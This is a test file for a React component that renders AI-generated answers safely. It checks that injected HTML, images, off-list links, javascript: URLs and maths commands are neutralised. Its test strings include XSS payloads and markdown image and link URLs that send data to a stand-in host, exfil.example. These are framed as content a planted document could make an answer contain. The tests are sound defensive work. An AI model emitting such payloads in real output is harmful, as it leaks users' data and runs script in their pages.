// What an answer may make the page do: each case is something a document could plant in one.

import { render } from "@testing-library/react";

import { AnswerText, isAllowedHref, splitBlocks } from "../src/ask/answer";

function answer(text: string, sources: number | null = 2, linkHosts: readonly string[] = ["docs.acme.example"]) {
  return render(<AnswerText text={text} sources={sources} sourceHref={(n) => `#source-1-${String(n)}`} linkHosts={linkHosts} />).container;
}

describe("an answer", () => {
  it("renders no HTML of its own", () => {
    const page = answer('Hi <img src="https://exfil.example/x" onerror="alert(1)"> <script>alert(1)</script><b>bold</b>');
    expect(page.querySelector("img, script, b, [onerror]")).toBeNull();
    // Shown as the text it is.
    expect(page.textContent).toContain('<img src="https://exfil.example/x" onerror="alert(1)">');
  });

  it("never loads an image, showing its alt text instead", () => {
    const page = answer("![the Q3 chart](https://exfil.example/?d=secret) and ![](https://exfil.example/2)");
    expect(page.querySelector("img")).toBeNull();
    expect(page.textContent).toContain("[image: the Q3 chart]");
    expect(page.innerHTML).not.toContain("exfil.example");
  });

  it("links only to the hosts the build allows", () => {
    const page = answer("[ours](https://docs.acme.example/plan) [theirs](https://exfil.example/?d=1) [js](javascript:alert(1)) [plain](http://docs.acme.example/x) https://exfil.example/bare");
    const links = [...page.querySelectorAll("a")];
    expect(links.map((a) => a.getAttribute("href"))).toEqual(["https://docs.acme.example/plan"]);
    expect(links[0]?.getAttribute("rel")).toBe("noopener noreferrer nofollow");
    expect(links[0]?.getAttribute("target")).toBe("_blank");
    expect(page.textContent).toContain("theirs");
    expect(page.innerHTML).not.toContain("javascript:");
  });

  it("links no host when the build allows none", () => {
    expect(answer("[ours](https://docs.acme.example/plan)", 2, []).querySelector("a")).toBeNull();
  });

  it("links a citation to its source once the answer is done", () => {
    const page = answer("Revenue grew [1] and the launch moved [2]; see also [3].");
    const cites = [...page.querySelectorAll("a")];
    expect(cites.map((a) => a.getAttribute("href"))).toEqual(["#source-1-1", "#source-1-2"]);
    expect(cites[0]?.getAttribute("aria-label")).toBe("Source 1");
    // [3] has no source: plain text.
    expect(page.textContent).toContain("[3]");
  });

  it("keeps citations plain while the answer streams", () => {
    const page = answer("Revenue grew [1]", null);
    expect(page.querySelector("a")).toBeNull();
    expect(page.textContent).toBe("Revenue grew [1]");
  });

  it("leaves [n] in code alone", () => {
    const page = answer("Use `items[1]` here:\n\n```\nrows[2] = 0\n```");
    expect(page.querySelector("a")).toBeNull();
    expect(page.querySelector("pre")?.textContent).toContain("rows[2] = 0");
  });

  it("renders maths without letting it link or run anything", () => {
    const page = answer("Growth is $\\frac{a}{b}$ and $\\href{https://exfil.example}{x}$ and $\\htmlClass{x}{y}$.");
    expect(page.querySelector(".katex")).not.toBeNull();
    expect(page.querySelector("a")).toBeNull();
    expect(page.innerHTML).not.toContain("exfil.example\"");
  });

  it("puts its headings under the page's, and wide tables in a box that scrolls", () => {
    const page = answer("# Summary\n\n### Detail\n\n##### Fine print\n\n| a | b |\n|---|---|\n| 1 | 2 |");
    expect(page.querySelector("h1")).toBeNull();
    expect([...page.querySelectorAll("h2, h3")].map((h) => `${h.tagName} ${h.textContent}`)).toEqual(["H2 Summary", "H2 Detail", "H3 Fine print"]);
    expect(page.querySelector("table")?.parentElement?.className).toContain("overflow-x-auto");
  });
});

describe("splitBlocks", () => {
  it("splits on blank lines, but never inside code or maths", () => {
    const text = "One\n\nTwo\n```\na\n\nb\n```\n\n$$\nx\n\ny\n$$\n\nEnd";
    expect(splitBlocks(text)).toEqual(["One", "Two\n```\na\n\nb\n```", "$$\nx\n\ny\n$$", "End"]);
  });

  it("keeps an unfinished fence open while it streams", () => {
    expect(splitBlocks("```\ncode\n\nmore")).toEqual(["```\ncode\n\nmore"]);
  });
});

describe("isAllowedHref", () => {
  it("allows https on a listed host only", () => {
    expect(isAllowedHref("https://Docs.Acme.Example/x", ["docs.acme.example"])).toBe(true);
    expect(isAllowedHref("https://docs.acme.example.evil.example/", ["docs.acme.example"])).toBe(false);
    expect(isAllowedHref("//docs.acme.example/x", ["docs.acme.example"])).toBe(false);
    expect(isAllowedHref(undefined, ["docs.acme.example"])).toBe(false);
  });
});
